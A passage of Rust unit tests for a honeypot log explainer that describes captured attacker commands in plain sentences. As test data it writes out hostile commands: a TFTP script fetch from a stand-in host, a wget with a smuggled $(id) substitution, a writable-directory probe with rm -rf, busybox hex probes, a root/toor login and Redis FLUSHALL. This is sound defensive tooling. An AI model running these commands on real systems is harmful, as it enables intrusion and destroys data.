        assert_eq!(clauses[1].text, "Makes x executable.");
        assert_eq!(marked(&detail, &clauses[1]), "x");
        assert_eq!(clauses[2].text, "Starts ./x.");
        assert_eq!(marked(&detail, &clauses[2]), "./x");
        // An address that is not a plain host gives no sentence.
        assert!(command_reading("wget http://$(id)/x").1.is_empty());
        let (detail, clauses) = command_reading("tftp -g 203.0.113.9 -r t.sh");
        assert_eq!(
            clauses[0].text,
            "Fetches a file from 203.0.113.9 over TFTP."
        );
        assert_eq!(marked(&detail, &clauses[0]), "203.0.113.9");
    }

    #[test]
    fn a_hostile_file_name_is_not_repeated_in_the_sentence() {
        let (_, clauses) = command_reading("chmod +x '<b>x</b>'");
        assert_eq!(clauses[0].text, "Makes a file executable.");
    }

    #[test]
    fn the_writable_directory_search_is_one_clause() {
        let input = ">/var/run/.x&&cd /var/run;>/mnt/.x&&cd /mnt;>/tmp/.x&&cd /tmp;rm -rf .x";
        let (detail, clauses) = command_reading(input);
        assert_eq!(clauses.len(), 2, "{clauses:?}");
        assert_eq!(clauses[0].text, "Tries 3 directories and creates an empty file in each, which shows where it can write.");
        // The search is the whole run; no single directory is the point.
        assert_eq!(
            marked(&detail, &clauses[0]),
            ">/var/run/.x&&cd /var/run;>/mnt/.x&&cd /mnt;>/tmp/.x&&cd /tmp"
        );
        assert!(clauses[0].whole_command);
        assert_eq!(clauses[1].text, "Deletes .x.");
        assert_eq!(marked(&detail, &clauses[1]), ".x");
        // One such redirect alone points at the file it creates.
        let (detail, clauses) = command_reading("> /tmp/.x");
        assert_eq!(marked(&detail, &clauses[0]), "/tmp/.x");
        assert!(!clauses[0].whole_command);
    }

    #[test]
    fn busybox_checks() {
        let (detail, clauses) = command_reading(
            "/bin/busybox wget;/bin/busybox echo -ne '\\x50\\x44\\x53\\x4c\\x4b\\x58'",
        );
        assert_eq!(
            clauses[0].text,
            "Calls wget without arguments, which shows whether the tool exists."
        );
        assert_eq!(
            clauses[1].text,
            "Prints the bytes written as hex: \u{201c}PDSLKX\u{201d}."
        );
        // The tool that is asked for, and the word that is decoded, without
        // its quotes.
        assert_eq!(marked(&detail, &clauses[0]), "wget");
        assert_eq!(
            marked(&detail, &clauses[1]),
            "\\x50\\x44\\x53\\x4c\\x4b\\x58"
        );
        let (detail, clauses) = command_reading("/bin/busybox ZZTEST");
        assert_eq!(clauses[0].rule, "shell.busybox-probe");
        assert_eq!(marked(&detail, &clauses[0]), "ZZTEST");
        assert_eq!(
            command_reading("/bin/busybox").1[0].rule,
            "shell.busybox-list"
        );
        // Bytes that are not printable are not turned into text.
        assert!(command_reading("echo -ne '\\x1b\\x5b'").1.is_empty());
    }

    #[test]
    fn console_words() {
        for (input, rule) in [
            ("enable", "console.enable"),
            ("config terminal", "console.configure"),
            ("linuxshell", "console.shell-word"),
            ("system", "console.shell-word"),
            ("sh", "shell.shell"),
            ("su", "shell.su"),
        ] {
            let (detail, clauses) = command_reading(input);
            assert_eq!(clauses[0].rule, rule, "{input}");
            // The word is the whole command: nothing in it to single out.
            assert!(clauses[0].whole_command, "{input}");
            assert_eq!(marked(&detail, &clauses[0]), input);
        }
    }

    #[test]
    fn sign_ins_point_at_the_pair() {
        let hp = json!({"eventid": "cowrie.login.failed", "username": "root", "password": "toor"});
        let detail = "login.failed: root / toor";
        let reading = for_event("cowrie", &hp, detail).unwrap();
        assert_eq!(marked(detail, &reading.clauses[0]), "root / toor");
        assert_eq!(
            reading.clauses[0].fields,
            vec!["honeypot.eventid", "honeypot.username", "honeypot.password"]
        );
    }

    #[test]
    fn connection_events() {
        let closed = for_event(
            "cowrie",
            &json!({"eventid": "cowrie.session.closed", "duration_ms": 903}),
            "closed after 903ms",
        )
        .unwrap();
        assert_eq!(closed.clauses[0].text, "The connection ended after 903 ms.");
        assert_eq!(duration(12_340), "12.3 s");
        assert_eq!(duration(125_000), "2 min 5 s");
        let option = for_event(
            "cowrie",
            &json!({"eventid": "cowrie.telnet.option", "command": "WONT", "option_name": "NAWS"}),
            "Telnet WONT NAWS",
        )
        .unwrap();
        assert_eq!(
            option.clauses[0].text,
            "Declined to use the Telnet option NAWS (window size)."
        );
        let accept = json!({"origin": "dionaea.connection.tcp.accept", "data": {"connection": {"protocol": "smbd"}}});
        assert_eq!(
            for_event("dionaea", &accept, "connection.tcp.accept")
                .unwrap()
                .clauses[0]
                .text,
            "Opened a TCP connection to the file-sharing service (SMB)."
        );
        // A service the table does not know gives no sentence.
        let unknown = json!({"origin": "dionaea.connection.tcp.accept", "data": {"connection": {"protocol": "somethingd"}}});
        assert_eq!(
            for_event("dionaea", &unknown, "connection.tcp.accept"),
            None
        );
    }

    #[test]
    fn redis_commands() {
        let hp = json!({"event": "command", "proto": "redis", "command": "FLUSHALL"});
        let detail = "redis: FLUSHALL";
        let reading = for_event("multipot", &hp, detail).unwrap();
        assert_eq!(
            reading.clauses[0].text,
            "Deletes every key in every database of the Redis server."
        );
        assert_eq!(marked(detail, &reading.clauses[0]), "FLUSHALL");
        let other = json!({"event": "command", "proto": "pop3", "command": "FLUSHALL"});
        assert_eq!(for_event("multipot", &other, "pop3: FLUSHALL"), None);
    }

    #[test]
    fn serialises_without_empty_offsets() {
        let reading = Reading {
            clauses: vec![whole(
                "Opened a connection.",
                "net.connect",
                &["honeypot.event"],
            )],
        };
        assert_eq!(
            serde_json::to_value(&reading).unwrap(),
            json!({"clauses": [{"text": "Opened a connection.", "rule": "net.connect", "fields": ["honeypot.event"]}]})
        );
    }
}
